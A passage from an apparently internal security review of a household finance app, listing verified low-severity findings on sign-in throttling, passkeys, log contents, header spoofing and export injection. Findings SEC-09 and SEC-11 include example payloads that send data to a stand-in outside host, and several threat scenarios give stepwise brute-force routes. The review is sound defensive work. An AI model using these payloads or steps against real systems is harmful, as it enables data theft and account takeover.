- **Verifier's assessment:** Opened src/identity/store.py:25-35, 140-148 and 585-640. verify_login takes no source. An unknown username calls self._throttle.record (602-603). A locked account returns 'locked' even when the password is right (611-613). A wrong password uses access_core.failure_outcome with MAX_FAILED_BEFORE_LOCK=5 and LOCK_SECONDS=900, account-wide (629-632). There is one process-wide FailureThrottle(600, 20, 60) (store.py:30-32, 144). access_core.py:59-98: once failures in the window go over 20, the delay is min(60, 2^over) (2 s at 21, 60 s from 26), and refused requests are not recorded. access_routes.py:271-277 returns 429 to every caller while now - last_failure_at &lt; delay, before any username is checked. SECURITY_MODEL.md:104 (SEC-05) describes per-source locking. That is implemented only in gateway/store.py (652-738: login_sources and the known-good exemption). SECURITY_MODEL.md:119 (X-8 residual) says 'per-source locking from wave 1 limits this', which is not true for the identity store and FI. Passkey sign-in (access_routes.py:466-505) bypasses both checks, as the finding says. Not a duplicate of any system-review finding I found. Low severity is right: denial of password sign-in only, nothing exposed.
- **Recommendation (after verification):** As proposed. Correct SECURITY_MODEL.md X-8 now to say FI and the identity store lock per account and throttle globally. Then port SEC-05 to the identity store: count failures per (user, forwarded client IP), exempt known-good sources from the account lock, and make the global throttle per source with a detection-only surge audit. This depends on fixing the X-Forwarded-For trust issue in R1214-SEC-08, because otherwise local callers can forge the source key.
- **Linked implementation items:** W1-13, W2-13

### R1214-SEC-03 — FI current-password checks on change-password, recovery codes and passkey set-up are unlimited, and a correct guess lets a stolen session register a passkey that skips password and TOTP and survives the victim's own password change

- **Expert:** security (security pass) · **Category:** authentication / session-to-persistence escalation · **Severity:** low · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Relation to panel findings:** deepens R1214-DOC-05
- **Evidence:**
  - `financial_trends_reporter/access_routes.py:347-362` — /api/change-password: check_current_password with no throttle, no failure count and no lock (the gateway's SEC-10 fix was not mirrored here).
  - `financial_trends_reporter/access_routes.py:406-422` — /api/totp/recovery-codes checks the current password the same unthrottled way. Only the later code check records into the global throttle.
  - `financial_trends_reporter/access_routes.py:513-528` — /api/passkey/register/options: unthrottled password oracle (the part R1214-DOC-05 recorded). The challenge rate limit applies only after a correct password.
  - `src/identity/store.py:428-430` — check_current_password runs scrypt outside self._lock, with no concurrency cap and no failure accounting. Parallel calls run parallel 32 to 64 MiB hashes.
  - `src/identity/store.py:320-332` — A self-service change (must_change=False) bumps the epoch but keeps passkeys. Only an admin reset (must_change=True) or a TOTP reset removes them.
  - `financial_trends_reporter/access_routes.py:466-505` — Passkey sign-in needs no password and no TOTP, and is not subject to the password lockout (by design, SECURITY_MODEL.md:71-76).
- **Threat scenario:** Attacker: someone holding a signed-in FI remote session cookie, for example a browser left signed in on a shared family computer or a stolen unlocked device, for up to 12 h. Steps: (1) script POST /api/passkey/register/options (or /api/change-password) with candidate passwords, in parallel, unlimited; (2) on success, register the attacker's own passkey; (3) sign in with it later from anywhere. No TOTP is needed, and the victim changing their own password does not remove it.
- **Impact:** A short-lived session becomes lasting read access to the owner's financial data at the grant's level (dollars or percent), until an admin resets the account or the victim notices the extra entry on /passkeys. Parallel guessing also lets one signed-in guest pin the host's memory.
- **Proposed fix:** Count current-password failures on all three routes toward the identity store's lock and a per-session limit (3 to 5), and end the session on the limit. Put a small semaphore on scrypt in the identity store. Require a fresh TOTP code, when enrolled, to register a passkey. Remove passkeys, or ask the person to review them, on a self-service password change. Log 'passkey added' prominently in the Admin app.
- **Verifier's assessment:** Opened access_routes.py:347-362 (change_password), 406-422 (totp_recovery_codes), 466-528 (passkey sign-in and register options) and 368-372 (_totp_user only requires a signed-in session user). All three routes call store.check_current_password and return 400 on a mismatch, with no failure count, throttle or lock. identity/store.py:428-430: check_current_password calls access_core.password_matches outside self._lock. verify_login runs under the RLock, but this path does not, and the identity store has no hash semaphore, unlike the gateway's --hash-concurrency. scrypt with N=2^16 and r=8 is about 64 MiB per hash (access_core.py:24, 34-35). store.py:320-332: set_password with must_change=False bumps the epoch but calls remove_passkeys only when must_change is set. Passkey sign-in requires no password or TOTP (access_routes.py:466-505). This adds material to R1214-DOC-05, which recorded only the passkey-options oracle (access_routes.py:513-522) as an untracked deferral. Change-password, recovery codes, the unbounded parallel scrypt and the passkey that survives a self-service password change are new, so 'deepens R1214-DOC-05' is correct. The precondition is a stolen signed-in FI session (HttpOnly, Secure, SameSite=Strict cookie, 12 h absolute lifetime), which keeps severity at low, with the persistence outcome as the aggravating factor.
- **Recommendation (after verification):** As proposed. Count current-password failures on all three routes into the identity store's lock and a per-session limit (3 to 5), and end the session at the limit. Run check_current_password under a small hash semaphore. Require a fresh TOTP code, when enrolled, for passkey registration. On a self-service password change, remove passkeys or prompt the person to review them. Show 'passkey added' prominently in the Admin app activity view.
- **Linked implementation items:** W2-14

### R1214-SEC-04 — Plan linking writes into a member's workspace as the gateway account without the reparse-point guard every other gateway job uses

- **Expert:** security (security pass) · **Category:** privilege boundary / link following · **Severity:** low · **Confidence:** medium
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Relation to panel findings:** new
- **Evidence:**
  - `src/gateway/fsguard.py:1-11` — Stated rule: the gateway's own jobs 'must check with has_reparse_point before reading or writing a path under a user's folder', and hold pinned() around the work, because a worker can turn a folder into a junction with no privilege.
  - `src/gateway/plan_links.py:88-110` — link(): mkdir of &lt;workspace>/saved_plans, dest.replace() of an existing linked_plan.rpx, unlink of -wal/-shm, copyfile and replace. All by name, with no has_reparse_point or pinned check.
  - `src/gateway/plan_links.py:45-50, 130` — _write_marker writes &lt;workspace>/local_state/plan_link.json (tmp plus replace) by name, for both link and unlink.
  - `src/gateway/supervisor.py:227-228, 252-253` — Same pattern, smaller effect: the gateway creates local_state/tmp and deletes local_state/worker.port.json by name before each worker start.
  - `src/gateway/backup_store.py:217-241, 402-423` — For contrast: backup and restore check has_reparse_point and hold fsguard.pinned around every read or move in the same workspace.
- **Threat scenario:** Attacker: a member whose worker account is compromised (the threat model treats worker accounts as untrusted, X-1). Precondition: code execution as the worker account, or another way to create a junction in its own folder; then the owner links a plan to that member from the admin console. Steps: replace &lt;workspace>/saved_plans (or local_state) with a junction to another member's users/&lt;B>/saved_plans (or local_state), or to any folder; wait for the admin to link or unlink a plan.
- **Impact:** Running as LocalSystem in per-account mode, the gateway renames member B's linked_plan.rpx aside, deletes its -wal/-shm and drops the linked copy there. It can also write a 'release' marker into B's local_state, so B's worker deactivates B's linked plan at its next start. File names are fixed and content is the owner's chosen plan, so this is an integrity and availability effect across members, not code execution.
- **Proposed fix:** Wrap the link and unlink work in fsguard: refuse when has_reparse_point(dest_dir or marker, workspace), and hold fsguard.pinned(dest_dir, workspace) and pinned(marker.parent, workspace) around the replace, unlink and copy steps, as restore_user does. Add a junction case to tests/test_gateway_plan_links_functional.py. Apply the same check to the supervisor's port-file unlink and tmp mkdir.
- **Verifier's assessment:** Opened src/gateway/fsguard.py:1-40. The module docstring requires the gateway's jobs to call has_reparse_point and hold pinned() before reading or writing under a user folder, and notes that junctions need no privilege. src/gateway/plan_links.py:45-50 and 88-135: link() does dest_dir.mkdir, dest.replace(...replaced_&lt;t>.rpx), unlink of -wal/-shm, copyfile to .copying and replace. _write_marker does mkdir, tmp write and replace. unlink() writes the 'release' marker. None of this calls fsguard. supervisor.py:225-228 and 245-253 create local_state/tmp and unlink the port file by name, also without fsguard. backup_store.py:210-245 (and the grep hits at 116-121, 191, 406-411) shows that backup and restore use has_reparse_point and pinned. accounts.py and secret_box.py confirm the service runs as LocalSystem in per-account mode. SECURITY_MODEL.md section 6b (152-164) does not mention junction risk for plan links. I did not verify that a worker account can replace its own saved_plans or local_state with a junction under the ACLs that accounts.ensure applies (fsguard's docstring asserts it can), so confidence is medium. The impact is cross-member integrity and availability with fixed file names and owner-chosen content. Low is right.
- **Recommendation (after verification):** As proposed. Before link and unlink, refuse when fsguard.has_reparse_point(dest_dir, workspace) or has_reparse_point(workspace/MARKER, workspace) is true. Hold fsguard.pinned around the replace, unlink, copy and marker writes, as restore_user does. Apply the same guard to the supervisor's local_state/tmp mkdir and port-file unlink. Add a junction case to tests/test_gateway_plan_links_functional.py and a note in SECURITY_MODEL.md section 6b.
- **Linked implementation items:** W3-08

### R1214-SEC-05 — The gateway defaults to the same-account launcher and does not refuse or warn when it serves the internet with it, which silently removes OS isolation between members

- **Expert:** security (security pass) · **Category:** insecure default / isolation · **Severity:** low · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Relation to panel findings:** new
- **Evidence:**
  - `src/gateway/server.py:201-204` — --launcher defaults to 'same-account' (documented as development and CI).
  - `src/gateway/server.py:312-317, 399-407` — Same-account uses NullAccountManager and SameAccountLauncher, and _secure_dir returns None, so the backup folder is not locked to the gateway account.
  - `src/gateway/server.py:455-503` — run_gateway checks loopback, origins and the tailscale serve status, but accepts --funnel-port + --data-root with the same-account launcher without a refusal or warning. health() (409-416) does not report the launcher.
  - `src/gateway/launchers.py:92-95` — States that isolation then 'rests on the per-worker token and the gateway alone'.
  - `documentation/OPERATIONS_RUNBOOK.md:418-431` — The production gateway.json passes --launcher per-account explicitly; a config that leaves it out still starts.
- **Threat scenario:** Precondition: the operator leaves out or mistypes --launcher per-account in gateway.json (for example after a reinstall or when copying a dev command). Attacker: a signed-in member who finds any path-confinement bug or code execution in the planner. Steps: exploit it in their worker, which then runs as the service account (LocalSystem when installed as a service), and read other members' workspaces, gateway.db and the backup key.
- **Impact:** Member-to-member isolation, and protection of the gateway's own secrets, rest entirely on application-level path checks. Nothing tells the owner that this mode is active.
- **Proposed fix:** Refuse to start with --funnel-port and --data-root unless --launcher per-account, or require an explicit --allow-same-account-on-funnel flag that is logged at error level. Show the launcher mode on the admin health page, with a warning for same-account.
- **Verifier's assessment:** Opened src/gateway/server.py:195-210: --launcher defaults to 'same-account', and the help text says 'development, CI'. server.py:305-317: anything other than per-account gives NullAccountManager and SameAccountLauncher. server.py:399-407: _secure_dir returns None unless per-account, so the backup folder is not locked to the gateway account. server.py:455-503: run_gateway checks loopback host, --funnel-port/--local-port, --public-origin, shared-view args and tailscale serve of the local port, but does not check the launcher mode with --funnel-port plus --data-root. health() at server.py:409-416 passes no launcher, and a grep of src/gateway/health.py for 'launcher' found nothing. launchers.py:92-95 says isolation then 'rests on the per-worker token and the gateway alone'. OPERATIONS_RUNBOOK.md:415-431 passes --launcher per-account explicitly. A grep found no other startup warning for same-account. The precondition is an operator misconfiguration plus a separate planner bug, so low is right. Not a duplicate.
- **Recommendation (after verification):** As proposed. Refuse to start with --funnel-port and --data-root unless --launcher per-account, or require an explicit, error-logged --allow-same-account-on-funnel override. Report the launcher mode in build_health and show a warning on the admin health page for same-account. Consider making per-account the default on Windows.
- **Linked implementation items:** W2-15

### R1214-SEC-06 — After a member's password is compromised, gateway two-factor codes can be guessed online at about 1,500 a day with no escalating lock and no alert

- **Expert:** security (security pass) · **Category:** authentication / second-factor brute force · **Severity:** low · **Confidence:** medium
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Relation to panel findings:** new
- **Evidence:**
  - `src/gateway/app.py:528-539, 556-574` — Each wrong TOTP code counts toward the per-IP and per-username throttle and record_failure. A new pending session is had by re-sending the known password.
  - `src/gateway/app.py:62-72` — Per-username throttle: 10 free failures per 600 s, then 2^n s up to 300 s. Surge alert only above 50 failures gateway-wide in 600 s.
  - `src/access_core.py:20-27, 59-65` — Per-source lock 5 and 15 min (sources rotate freely behind Funnel). The account-wide lock at 50 failures lasts a fixed 15 minutes, then resets to 0, with no escalation.
  - `src/gateway/store.py:711-738, 752-759` — record_failure and touch_login. The real user's next sign-in also clears the account-wide count.
  - `src/gateway/totp.py:14-16, 36-48` — 6 digits, a window of plus or minus 1 step: 3 codes accepted per guess.
- **Threat scenario:** Attacker: an internet stranger who has a member's password (reused or phished). Steps: sign in with the password, then submit TOTP guesses from rotating source addresses, about 15 per 10 minutes, taking the 15-minute account lock after every 50. That is about 1,500 guesses a day, each with a 3-in-a-million chance (about 0.45% a day, about 13% a month). The rate stays under the 50-per-10-minute surge alert.
- **Impact:** The second factor gives much less protection than it appears to over weeks. Each failure appears only as a 'totp failed' audit row that nobody is alerted to. Success gives a full member session: the planner with their household data, and Financial Insight.
- **Proposed fix:** Escalate the account lock after repeated second-factor failures that follow a correct password (for example double each time, or lock until an admin unlocks after N), and add a per-account surge alert (for example 10 second-factor failures in 24 h) on the admin health page. Consider telling the user at their next sign-in that there were failed code attempts.
- **Verifier's assessment:** Opened src/gateway/app.py:61-80 (per-IP 10 free failures and up to 300 s; per-username 10 free failures per 600 s and up to 300 s; surge audit at 50 gateway-wide), 456-470 (_throttled and _count_failure, where the surge check is detection only), 486-505 (login creates a 'pending' session after the password is accepted) and 528-574 (_code_failed calls _count_failure and store.record_failure, and _code_step checks the throttle and is_locked). gateway/store.py:686-738: verify_password deliberately does not clear counts on a correct password. record_failure keeps a per-source lock of 5 failures and 15 min, and an account-wide lock at MAX_FAILED_ACCOUNT=50 for LOCK_SECONDS=900 that resets to 0 when it starts (access_core.failure_outcome), with no escalation. store.py:752-759: touch_login clears the account-wide count. totp.py:14-48: 6 digits and WINDOW=1, so up to 3 codes are accepted per guess. My arithmetic: the per-username throttle allows about 15 to 18 failures per 10 min, so reaching 50 takes about 30 min, followed by a 15-min lock. That is about 1,500 to 1,600 guesses a day, roughly 0.45% a day, and stays under the 50-per-window surge alert. The rate is an estimate, not measured, hence medium confidence. The precondition is a compromised member password, so low is right. Not a duplicate.
- **Recommendation (after verification):** As proposed. Escalate the account-wide lock after repeated second-factor failures that follow a correct password (for example a doubling lock, or an admin unlock after N), add a per-account second-factor failure alert (for example 10 in 24 h) to the admin health page, and tell the user about failed code attempts at their next sign-in.
- **Linked implementation items:** W3-09

### R1214-SEC-07 — Failed sign-ins store the raw attempted username in the gateway audit log and the FI activity log, so a password typed into the username field is kept and shown to admins

- **Expert:** security (security pass) · **Category:** sensitive data in logs · **Severity:** low · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Relation to panel findings:** new
- **Evidence:**
  - `src/gateway/app.py:252-256, 488-501` — On a failed login, _actor(check.user_id, username) with user_id None for an unknown name keeps the submitted username as actor_username.
  - `src/gateway/store.py:341-357` — audit() stores actor_username (up to 64 characters). read_audit returns it to the admin console.
  - `financial_trends_reporter/access_routes.py:284-300` — _log('sign-in failed' / 'locked out' / 'two-factor code failed', attempted) records the submitted username (up to 64 characters) in the identity store's activity table, which the Admin app reads.
- **Threat scenario:** Actor: a household member who types their password into the username box, which is common on mobile and with autofill. Exposure: an admin, or anyone who later gets gateway.db, identity.db or a backup of them, can read the password in clear text next to the source IP and time.
- **Impact:** A user's password is kept in clear text in long-lived logs, against the 'audit log never holds passwords' claim (store.py module docstring, identity store log comment at :640).
- **Proposed fix:** For unknown usernames, log only a fixed marker or a short keyed hash. Log the username only when it matches an account. Purge existing rows whose actor_username matches no user.
- **Verifier's assessment:** Opened src/gateway/app.py:252-256. _actor keeps the passed username when no gateway_identity is set, which is the case before sign-in. app.py:486-497: on a failed login, store.audit(event, actor=_actor(check.user_id, username)), where username = login_username(body['username']), which is strip().lower()[:64] (signin_throttle.py:18-20). gateway/store.py:340-355 stores actor_username[:64], and read_audit returns it. The store module docstring (store.py:1-6) says the audit log never holds passwords. FI: access_routes.py:284-300 logs attempted = raw body username[:64] as details for 'locked out', 'sign-in failed' and 'two-factor code failed'. identity/store.py:640-646 log_event stores details[:300], under the comment 'never holds passwords'. One nuance: the gateway lowercases the value, so a password stored there loses its case. FI keeps it verbatim. Low is right.
- **Recommendation (after verification):** As proposed. For failed attempts with no matching account, log a fixed marker or a short keyed hash (HMAC with a server secret) instead of the submitted text, and log the username only when it matches an account. Purge existing audit and activity rows whose actor or details username matches no account.
- **Linked implementation items:** W4-11

### R1214-SEC-08 — Any local account can connect straight to the gateway Funnel listener or FI 5058 and choose X-Forwarded-For, which forges audit source addresses and evades per-source lockouts

- **Expert:** security (security pass) · **Category:** authentication / trust in client-supplied headers · **Severity:** low · **Confidence:** medium
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Relation to panel findings:** new
- **Evidence:**
  - `src/gateway/app.py:174-180, 276-289` — On the 'funnel' listener the client IP is the right-most X-Forwarded-For entry. Proxy headers are refused only on the 'local' listener; the funnel listener accepts any caller on loopback.
  - `src/access_core.py:137-144` — forwarded_client_ip trusts the last entry; correct only when Funnel is the sole client.
  - `src/gateway/store.py:652-676` — Per-source lock keys and the known-good exemption from the account-wide lock both use this address.
  - `financial_trends_reporter/access_routes.py:118-121, 460, 503, 568` — FI uses the same address for activity-log sources, the passkey challenge rate bucket and the recorded passkey source.
- **Threat scenario:** Attacker: another local Windows account on the host, for example a compromised worker account (rpw_N), which the project treats as untrusted. Steps: connect to 127.0.0.1:&lt;funnel-port> or 127.0.0.1:5058 and send X-Forwarded-For with a fresh address each request (rotating per-source buckets), or with a victim's known-good home address (so the account-wide lock does not apply), or with any address to plant false entries in the audit and activity logs.
- **Impact:** Lockout and IP throttling become per-username only for this attacker, and audit attribution cannot be trusted for loopback-originated traffic. The per-username throttle still bounds password guessing.
- **Proposed fix:** Treat X-Forwarded-For as trustworthy only when the connecting socket belongs to the Tailscale process. On Windows, check the owning PID of the remote end with the TCP table (winapi already reads listener PIDs). Otherwise use the socket address, or refuse. At minimum, record in the audit row when the header was taken from a non-Tailscale peer.
- **Verifier's assessment:** Opened src/gateway/app.py:174-180. _client_ip uses forwarded_client_ip on the 'funnel' listener and the socket address otherwise. app.py:276-289: proxy headers are refused only when listener == 'local'. The funnel listener has no check on who the connecting peer is, and a grep for Tailscale-*/peer PID checks in app.py, server.py, access_routes.py and listeners.py found nothing. access_core.py:129-144: forwarded_client_ip trusts the right-most entry. gateway/store.py:652-738 keys per-source locks and the known-good exemption on this value. FI: access_routes.py:118-121 (activity source), 460 (passkey signin challenge rate bucket), 503 (use_passkey source) and 568 also use the header on the remote listener. listeners.py:1-30 confirms that the port is the only trust boundary. The incremental gain is limited: an internet attacker can already rotate sources through Funnel. The new capabilities are spoofing a victim's known-good address to bypass the account-wide lock (which requires knowing that address) and forging audit sources. The precondition is code running under another local account, for example a compromised rpw_N worker. Loopback TCP being reachable across Windows accounts is standard but was not checked on this host, hence medium confidence. Not a duplicate: R1214-ARC-03 is about binding the port, not connecting to it.
- **Recommendation (after verification):** As proposed. Trust X-Forwarded-For on the funnel and 5058 listeners only when the TCP peer is owned by tailscaled (owning PID from the TCP table, as winapi already does for listeners). Otherwise use the socket address or refuse. At minimum, mark audit and activity rows whose forwarded address came from a non-Tailscale peer. Fix this before porting per-source locking to FI (R1214-SEC-02).
- **Linked implementation items:** W2-12

### R1214-SEC-09 — Workbook builder writes imported text through openpyxl, which turns any string starting with '=' into a live Excel formula; the desktop download saves and auto-opens the file without Mark-of-the-Web

- **Expert:** security (security pass) · **Category:** formula-injection / export · **Severity:** low (raised as medium; lowered by the verifier) · **Confidence:** medium
- **Inspection status:** finding_identified · **Verification status:** partially_confirmed
- **Relation to panel findings:** new
- **Evidence:**
  - `src/reporting/workbook_common.py:143-155` — write_cell passes the value straight to ws.cell(value=...). It does not set data_type to string and does not quote a leading '='.
  - `C:/Users/MattHartzman/AppData/Local/Programs/Python/Python312/Lib/site-packages/openpyxl/cell/cell.py:198` — Installed openpyxl 3.1.5 (library, not repo): a str value of length > 1 that starts with '=' is stored as TYPE_FORMULA.
  - `src/reporting/workbook_common.py:1125` — The code already knows that openpyxl formula cells are plain strings that start with '='.
  - `src/reporting/sheets_allocation_helpers.py:1316,1325,1729-1731,1872-1873` — Every holding's account display name and symbol are written raw.
  - `src/reporting/sheets_strategy.py:1522-1523,1652-1653` — Tax-loss opportunity rows write the account name and symbol raw.
  - `src/broker_activity/fidelity.py:88` — The imported symbol is only upper-cased. No symbol character check runs on the import path. The only symbol regex, pricing_service.py:81, is for the tester route, and it allows '=' anyway.
  - `src/server_services/pricing_service.py:81` — SYMBOL_PATTERN ^[A-Z0-9.^=\-]{1,15}$ is used only by the price tester.
  - `src/desktop_api.py:173-199,236-244` — Desktop workbook download: write_bytes into Downloads, then os.startfile. The file gets no Zone.Identifier, so Excel opens it outside Protected View.
- **Threat scenario:** Attacker: whoever writes a malicious import file that the owner or a family member loads into their own plan. Examples are a crafted broker activity CSV, a holdings CSV, or a plan-set zip or CSV received from someone else. The attacker puts an account name or symbol such as =WEBSERVICE("https://x.example/?"&&lt;cell refs>) or =HYPERLINK(...) into the file. The import accepts it as text. The next workbook build writes it as a formula in the Holdings and Tax-Loss sheets. In desktop mode the workbook is saved without Mark-of-the-Web and opened automatically, so Excel calculates on open outside Protected View. Precondition: the victim must import attacker-supplied data. Who can be attacked does not change in remote mode: each member only builds their own plan.
- **Impact:** Silent formula execution in the household's main deliverable. A WEBSERVICE or HYPERLINK formula can send workbook figures (balances, net worth) to an outside host. At minimum, wrong cells appear. Whether WEBSERVICE fires without a prompt depends on the Excel version and policy, and this was not validated.
- **Proposed fix:** Add a text sink in write_cell (and write_hdr and section_title). When a str value starts with '=', set cell.data_type = 's' after assignment, or write it through openpyxl's string-only path. Add a regression test that writes '=1+1' and asserts data_type 's'. Also check imported symbols against a strict charset at the broker and holdings import boundary, for example ^[A-Z0-9.\-/ ]{1,15}$ with no leading '=', '+', '-' or '@'.
- **Verifier's assessment:** Mechanism confirmed. src/reporting/workbook_common.py:143-154: write_cell calls ws.cell(value=value) and never sets data_type. Installed openpyxl cell.py:196-201: a str of length > 1 that starts with '=' becomes data_type 'f'. The repo has no data_type, quotePrefix or neutralisation anywhere under src (grep found nothing). workbook_common.py:1129 shows the code already treats '='-prefixed strings as formulas. Raw sinks confirmed: sheets_allocation_helpers.py:1316 (display_account of the holdings account) and 1325 (h['sym']), 1729/1731 and 1872/1873 (trade and deferred-trade account and symbol). sheets_strategy.py:1522-1523 is the tax-loss table. Correction: 1652-1653 is the 0% LTCG gain-harvesting table, not tax-loss, but it is the same raw-write pattern. person_labels.display_account (59+) passes non-member ids through unchanged. Input side: fidelity.py:88 only upper-cases the symbol. The holdings CSV rule (csv_exchange/core.py:79) checks only that columns are present and numeric, so account and symbol text is not validated. pricing_service.py:81 SYMBOL_PATTERN is used only at lines 113 and 147 (tester), and it allows '='. Desktop path confirmed: desktop_api.py:185-200 writes the bytes into Downloads, then _open_path calls os.startfile (236-244). No Zone.Identifier is written, so Protected View does not apply. Severity is lower than stated for this deployment. Broker activity CSVs are downloaded by the user from the broker's own site, so an attacker would have to compromise the broker. The realistic vector is the owner importing a holdings or plan-set file that someone else wrote, which is unusual in a household. The only other source is text the user typed themselves (self-injection). In remote mode the workbook arrives through a browser download that gets Mark-of-the-Web, so Protected View applies there. Whether Excel runs WEBSERVICE without a prompt was not validated. Not a duplicate: the system review's coverage row 136 lists formula injection only as an open question.
- **Recommendation (after verification):** Do as proposed. In write_cell, write_hdr and section_title, set c.data_type = 's' after assignment when isinstance(value, str) and value.startswith('='). Write the formulas the builder intends through a separate explicit helper, so they are not swept up by this change. Add a regression test that writes '=1+1' through write_cell and asserts data_type == 's'. Also check account and symbol charsets at the holdings and plan-set CSV import boundary and at the broker parsers. Optionally write a Zone.Identifier ADS (ZoneId=3) on the desktop-saved workbook, or stop auto-opening it. Correct the evidence: sheets_strategy.py:1652-1653 is the gain-harvesting table.
- **Linked implementation items:** W2-16

### R1214-SEC-10 — CSV exports never neutralise spreadsheet formulas: Monarch merchant, statement and notes text, broker descriptions and account names are exported raw

- **Expert:** security (security pass) · **Category:** csv-injection / export · **Severity:** low · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Relation to panel findings:** new
- **Evidence:**
  - `src/csv_exchange/core.py:493-507` — export_dataset writes cells 'as stored' through csv.writer.
  - `src/csv_exchange/flat_csv.py:25-34` — dataset_csv_text writes every column as stored.
  - `src/stores/datasets.py:49-52` — ytd_transactions columns include Merchant, Original Statement, Notes and Account.
  - `src/monarch_import.py:152-157` — Monarch CSV text is copied into rows after strip() only.
  - `src/csv_exchange/plan_set.py:52-84` — The plan-set zip (also /api/admin/csv-backup, admin_service.py:157-166) includes the ytd group, so transactions are in it.
  - `src/investment_income.py:154-158` — The CSV 'the owner hands the accountant' includes raw broker description and account text.
  - `src/server/sales_routes.py:415-426` — investment_income.csv is served as an attachment.
  - `src/csv_exchange/text_csv.py:38-42` — A plain csv.writer. A repo-wide grep found no formula-prefix neutralisation helper anywhere.
- **Threat scenario:** Attacker: a compromised data provider (Monarch), or a third party whose text reaches the household's transaction feed and starts with '=', '+', '-' or '@'. Examples: a payee or merchant descriptor, a payment memo that Monarch shows as Merchant, or a crafted broker or Monarch file the user imports. The text is stored, masked only for account numbers, and exported unchanged in ytd_transactions.csv, plan-set.zip or investment_income_&lt;year>.csv. The owner or their accountant then opens the file in Excel. Precondition: the attacker controls the leading characters of a field. For card-network merchant names this is hard. It is easier through Notes, account names and crafted import files.
- **Impact:** Formula execution when the CSV is opened in Excel. A downloaded file opens in Protected View until editing is enabled. HYPERLINK or WEBSERVICE can then send other cells, which may hold transaction amounts. The accountant hand-off file widens the audience to someone outside the household.
- **Proposed fix:** Add one shared csv_safe_cell() in csv_exchange/text_csv. Prefix a ' (or a tab) to any text cell whose first non-space character is = + - @, or that starts with \t or \r, and leave real numbers unchanged. Use it in rows_to_text, dataset_csv_text, export_dataset, split_plan_rows and investment_income.to_csv. On import, strip that prefix so exports round-trip byte-stably, and keep the existing round-trip tests passing.
- **Verifier's assessment:** Confirmed. csv_exchange/core.py:491-505: export_dataset writes cells as stored through csv.writer. flat_csv.py:25-34: dataset_csv_text does the same. stores/datasets.py:48-51: YTD_TRANSACTIONS_COLUMNS includes Merchant, Account, Original Statement and Notes. monarch_import.py:152-157 copies Monarch CSV text after strip() only. plan_set.py:25 EXPORT_GROUPS includes 'ytd', and lines 51-83 export every replace-mode dataset in those groups. admin_service.py:157-166 build_csv_backup_zip returns the same bytes. investment_income.py:154-158 to_csv writes account, symbol and description raw through text_csv.rows_to_text (text_csv.py:38-42, a plain csv.writer). sales_routes.py:415-426 serves it as an attachment, REMOTE_OK. A grep found no formula-prefix neutralisation helper in src. Severity low is right. A downloaded CSV opens in Protected View, the leading characters are attacker-controlled only through Notes, account names or crafted import files, and card-network merchant strings are hard to control. Not a duplicate: system review row 136 records this only as an open question.
- **Recommendation (after verification):** As proposed. Add one csv_safe_cell() in text_csv and apply it in rows_to_text, dataset_csv_text, export_dataset and split_plan_rows. It must leave real numbers, including negative amounts like -12.30, unchanged so the Amount columns still parse. Strip the prefix on import so round-trip tests stay byte-stable. At minimum, apply it to investment_income.to_csv, the accountant hand-off file.
- **Linked implementation items:** W2-16

### R1214-SEC-11 — The offline HTML dashboard puts account names and symbols into an inline script with json.dumps, which leaves '&lt;/script>' unescaped, and inserts symbols and member nicknames into the HTML without escaping

- **Expert:** security (security pass) · **Category:** html-injection / export · **Severity:** low · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Relation to panel findings:** new
- **Evidence:**
  - `src/reporting/dashboard.py:33-46` — const HOLD=json.dumps(holdings). json.dumps does not escape '&lt;' or '/', so an account display name or symbol containing &lt;/script> ends the script block.
  - `src/reporting/dashboard.py:187-188` — __DATA_SCRIPT__ sits inside &lt;script>.
  - `src/reporting/dashboard.py:299-321` — _esc is applied to the couple names, but ss_claim is built from the raw nicknames n1 and n2.
  - `src/reporting/dashboard.py:340-357` — __STATE__, __PRICES__ and __SS_CLAIM__ are substituted without escaping.
  - `src/reporting/dashboard.py:567` — prices_str joins PRICE_CACHE keys, which are the holdings symbols, raw.
  - `src/reporting/dashboard.py:424-440` — HOLD holds display_account(acct) and the symbol from the plan's positions.
  - `src/server/workbook_routes.py:626-640` — /files/&lt;path> serves the workspace output, including retirement_dashboard.html, inline.
  - `src/http_runtime/security_headers.py:22-24` — The planner CSP is script-src 'self', img-src and connect-src 'self'. Inline injection on the served copy is blocked, but same-origin &lt;script src=/frontend/js/...> loads are not.
- **Threat scenario:** Attacker: the author of a malicious import file (holdings or plan-set CSV, broker activity file) or a shared plan file, whose account name, symbol or nickname contains markup such as &lt;SCRIPT SRC=https://x.example/a.js>&lt;/SCRIPT>. Broker symbols are upper-cased, which does not stop this. After the next build, the user opens retirement_dashboard.html from the output folder or a copy (file://, no CSP), and the attacker's script runs with every figure in the page available. Served at /files/ on the planner origin, the CSP stops inline and outside scripts and outside network requests. The injected HTML can still load the planner's own modules from 'self' and use data-on-* action markup, which needs a user interaction. Not validated.
- **Impact:** Net worth series, holdings and plan figures in the offline dashboard can be sent to an outside host when the file is opened locally. Script can run with the user's file:// privileges in their browser.
- **Proposed fix:** Serialise the data script with json.dumps(...).replace('&lt;','\\u003c').replace('>','\\u003e').replace('&','\\u0026'), or move the data into &lt;script type="application/json"> read with JSON.parse. Apply _esc to __STATE__, __PRICES__ and __SS_CLAIM__ (n1 and n2). Consider serving the dashboard from /files/ as an attachment instead of inline. Add a test that builds with an account name of '&lt;/script>&lt;b>x' and asserts the output contains no live tag.
